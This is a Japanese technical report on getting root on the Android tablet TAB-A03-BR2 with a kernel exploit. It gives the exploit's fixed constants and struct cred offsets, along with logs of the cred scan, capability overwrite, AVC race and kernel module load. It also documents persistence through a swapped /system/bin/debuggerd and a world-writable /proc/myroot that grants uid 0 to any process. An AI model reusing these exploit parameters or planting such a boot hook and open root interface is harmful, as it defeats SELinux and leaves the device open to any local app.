# BR2 互換性：静的判定と実測

2026-11-10 に TAB-A03-BR2 を実機接続して測定した。本節は、コードが固定している値と BR2 での実測結果を対にし、測定していない項目を未検証として明示する。

## 実測した BR2 の値

```sh
getprop ro.product.model     TAB-A03-BR2
getprop ro.build.display.id  02.04.000 release-keys
getprop ro.build.type        user
getprop ro.hardware          pxa1928
getprop ro.serialno          0C8R236091
getprop ro.secure            1
getprop ro.debuggable        0
getprop ro.adb.secure        1
getenforce                   Permissive（素の状態では Enforcing）
/proc/version                Linux version 3.10.33 (builduser@BuildPC)
                             (gcc 4.9.x-google 20140827) #2 SMP PREEMPT
                             Mon Nov 25 22:24:06 JST 2019
/proc/cpuinfo                part 0xd03（Cortex-A53、ARMv8.0）
/proc/meminfo                MemTotal 1,973,852 kB
/proc/iomem                  System RAM 01000000-7fffffff
                             01080000-01ab7c63 Kernel code
                             01b4a000-01ce212f Kernel data
/proc/partitions             mmcblk0、全 18 パーティション（12.1 節）
```

`ro.build.type=user`、`ro.secure=1`、`ro.adb.secure=1`、`ro.debuggable=0` の
4 値は BS と同一で、`adb root` が拒否される条件も同じである。

BS との差はビルド番号とカーネルのビルド日時だけ。`System RAM` の範囲は完全に一致した。

## コードが固定している値

`src/tools/k178.c` が使う値である。右列は BR2 で実測した結果。

| 依存 | 値 | BR2 での結果 |
| --- | --- | --- |
| `PAGE_OFFSET_V` | `0xffffffc000000000` | cred が見つかった（合致） |
| `MEMSTART` | `0x01000000` | `read_iomem()` が実行時に読む。BR2 も同じ値 |
| `CRED_STEP` | 192 | cred を 192 バイト単位で歩いて当たった |
| `ALPHABET` | 192 (`0xc0`) | ゲートが `word=192` で rc=0（合致） |
| `ALPHA_FD` | 192 | fd 表に収まった |
| `CLASS_FD` | 4 | `validate` で dma-buf が fd 4 になった |
| `ION_SLOT` | 3000 | `/dev/ion` を 3000 に退避できた |
| cred オフセット | `+4, +40, +48, +56, +64` | `cap_effective` への書き込みが効いた |

`struct cred` の配置はカーネル版とビルド設定で決まる。BR2 は `3.10.33 #2` で BS と版が同じなので一致した。これは推定ではなく、cred を見つけて実際に root が取れたことによる裏づけ。

## `validate` の実測

副作用のない 4 バイト書き込みの確認が、BR2 でそのまま通った。

```
ion fd=3000
iomem: System RAM 0x01000000..0x7fffffff
dma-buf fd=4 iova=0x80000000
gate(word=0)   rc=-1 errno=14  want -1
gate(word=192) rc=0 errno=0  want 0
word at +4: 0x80000000 (want 0x80000000)
VALIDATE PASS
```

## 初回 root の実測

以前の実行が残した `calibinit.sh` を `calibinit.sh.parked` に退避して再起動し、`Enforcing`・`/proc/myroot` なし・モジュール未ロードの状態から始めた。attempt 6 で通った。

```
cred scan probes=10106880 hits=123 granted=15 cred=0xffffffc07547e540
AVC win phys=0x73599540 off=1280 probes=280277 stores=209
after avc: module_errno=8 (8 = capability check passed)
init_module rc=0 errno=0 (156576 bytes)
hook: target=/system/bin/debuggerd (real=/system/bin/debuggerd.real)
hook: /system/bin/debuggerd.real relabelled to u:object_r:debuggerd_exec:s0
hook: /system/bin/debuggerd relabelled to u:object_r:system_file:s0
RESULT ROOT uid=0 (persistent)
```

`stores=209` は BS の実測（392〜2415）より少なく、AVC ノードが早く見つかった。

## 永続化の実測

再起動 2 回とも、payload が init ドメインで走って root を戻した。

```
CHAREPA_BOOT: context=u:r:init:s0
CHAREPA_BOOT: init_module rc=0 errno=0 (Success) bytes=156576
CHAREPA_BOOT: write /proc/myroot rc=1 errno=0 uid now 0
```

ラベルも維持される。

```
debuggerd       u:object_r:system_file:s0      713240
debuggerd.real  u:object_r:debuggerd_exec:s0    25820
```

フックは `/system` にあるので、端末側のアプリを削除しても戻る。別の実装で `pm uninstall` の後に再起動して `uid=0(root)` を実測した。

## モジュールが要求するシンボル

```
commit_creds  prepare_kernel_cred  selinux_enforcing
kallsyms_lookup_name  printk  proc_create_data  remove_proc_entry
```

すべて `kallsyms_lookup_name()` 経由で解決する。ハードコードされたアドレスは無い。BR2 で `init_module rc=0` が返ったので、7 件とも解決できたことが動作から分かる。`become_root()` が `-ENOENT` を返せば `myroot_init()` が失敗してロードが拒否されるため、ロード成功は解決成功の証拠になる。

## vermagic

```
vermagic=3.10.33 SMP preempt mod_unload aarch64
```

ビルド日時を含まない。BR2 のカーネルは 2019-11-25 ビルドだが、版・SMP・preempt・アンロード可否・アーキが同じなので一致した。`__versions` セクションを使っていないので CRC 照合も不要。

## 実行時に解決している箇所

| 対象 | 解決方法 | BR2 での結果 |
| --- | --- | --- |
| RAM 範囲 | `/proc/iomem` の `System RAM` 行 | BS と同じ |
| system ブロックデバイス | `soc.1/by-name/system` と `by-name/system` を順に試す | `soc.1/by-name/system` で開けた |
| フック先 | `/init.rc` と `/init.${ro.hardware}.rc` を読み、`class main` のサービスを選ぶ | `debuggerd` を選んだ |

## 実測で判明した差分

`calibinit` のサービス定義は `/init.rc` ではなく **`/init.pxa1928.rc`** にあった。

```
service calibinit /system/bin/calibinit.sh
    class main
    oneshot
```

`/init.rc` は `import /init.${ro.hardware}.rc` でこれを読む。以前のコードは `/init.rc` だけを読んでいたので、この個体が実際に使っていたフックを見落としていた。現在は両方を読む。BR2 では `debuggerd` も `class main` なので、この版では `debuggerd` が選ばれた。

## 未検証のまま残るもの

- `avc_node` の位置 —— 起動ごとに動く。BR2 では attempt 6 で当たったが、再起動ごとに当たり待ちが必要
- 日本語版 BR2（型番・ビルド番号が違う個体）—— 未接続
- `calibinit.sh` を使う経路 —— 退避したため、この版では未使用。BS の `init.rc` に `calibinit` が無いので、この経路は実機で一度も走っていない
- アプリ削除後に `pm install` し直さずに再 root する経路 —— 未実施（フックは `/system` に残るので不要）

## 接続中の端末の状態（2026-12-05 実測）

Debian に接続した BR2 を再度読んだ値である。

```
uid=2000(shell)  context=u:r:shell:s0      起動直後
Permissive                                  /proc/myroot が書き込みを受けた後
/proc/myroot                                root:root 0666
/system/bin/debuggerd                       u:object_r:system_file:s0      713240
/system/bin/debuggerd.real                  u:object_r:debuggerd_exec:s0    25820
/system/lib/modules/myroot.ko               156576
/system/lib/modules/rootload                705712
/proc/modules                               myroot 2330 0 - Live
/system                                      ext4 rw,seclabel
pm list packages                            68 件（このリポジトリのアプリは入っていない）
```

`calibinit.sh` は退避したまま存在しない。`calibinit.sh.parked`（506 バイト）と
`calibinit.sh.bak-1794051624`（138 バイト）が残っており、`/init.pxa1928.rc` の
`service calibinit` 定義も残っている。したがって起動時の復元は `debuggerd` の
差し替えだけで行われる。

`echo 1 > /proc/myroot` は現在も `uid=0(root)` を返し、`getenforce` は
`Permissive` になる。フックは設置済みで、`debuggerd.real` のラベルも正しい。

## 結論

**BR2 で root が取れ、再起動を越えて永続化することを実測した。** BS と同じ手順で通る。

`src/tools/hunt2.sh` は窓を順に回すハンターで、`k178` の窓を実測で決める。
